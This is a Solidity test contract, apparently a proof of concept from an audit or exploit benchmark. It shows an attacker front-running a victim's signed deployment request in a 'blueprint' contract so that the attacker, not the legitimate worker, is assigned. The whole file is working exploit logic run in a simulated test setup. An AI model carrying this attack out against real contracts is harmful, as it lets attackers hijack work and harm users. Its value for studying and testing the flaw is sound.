// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_149_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address attacker = address(0xA77AC);

        _registerWorker();

        bytes32 pidA = keccak256("pidA");
        bytes32 reqA = _createPublicRequest(address(0xB0B), pidA);

        vm.prank(workerAddress);
        bool okBefore = _probe(
            "legitWorkerClaim",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pidA, reqA)
        );
        assertTrue(okBefore, "legitimate worker claim before attack failed");

        (bytes32 pidB, bytes32 reqB) = _createVictimSignedRequest();

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pidB, reqB);

        (, address deployWorker) = blueprint.requestDeploymentStatus(reqB);
        assertEq(deployWorker, attacker, "attacker was not assigned as worker");

        vm.prank(workerAddress);
        bool okAfter = _probe(
            "legitWorkerClaim",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pidB, reqB)
        );
        assertFalse(okAfter, "legitimate worker claim should revert after attacker front-run");
    }

    function _registerWorker() private {
        vm.prank(workerAddress);
        blueprint.setWorkerPublicKey(hex"1234");
    }

    function _createPublicRequest(address user, bytes32 pid) private returns (bytes32 reqId) {
        vm.prank(user);
        reqId = blueprint.createProjectIDAndDeploymentRequest(pid, "proposalA", "https://server");
    }

    function _createVictimSignedRequest() private returns (bytes32 pid, bytes32 reqId) {
        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        string memory proposal = "proposalB";
        string memory server = "https://server";

        pid = keccak256("pidB");
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, server);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(victim);
        reqId = blueprint.createProjectIDAndDeploymentRequestWithSig(pid, proposal, server, sig);
    }
}
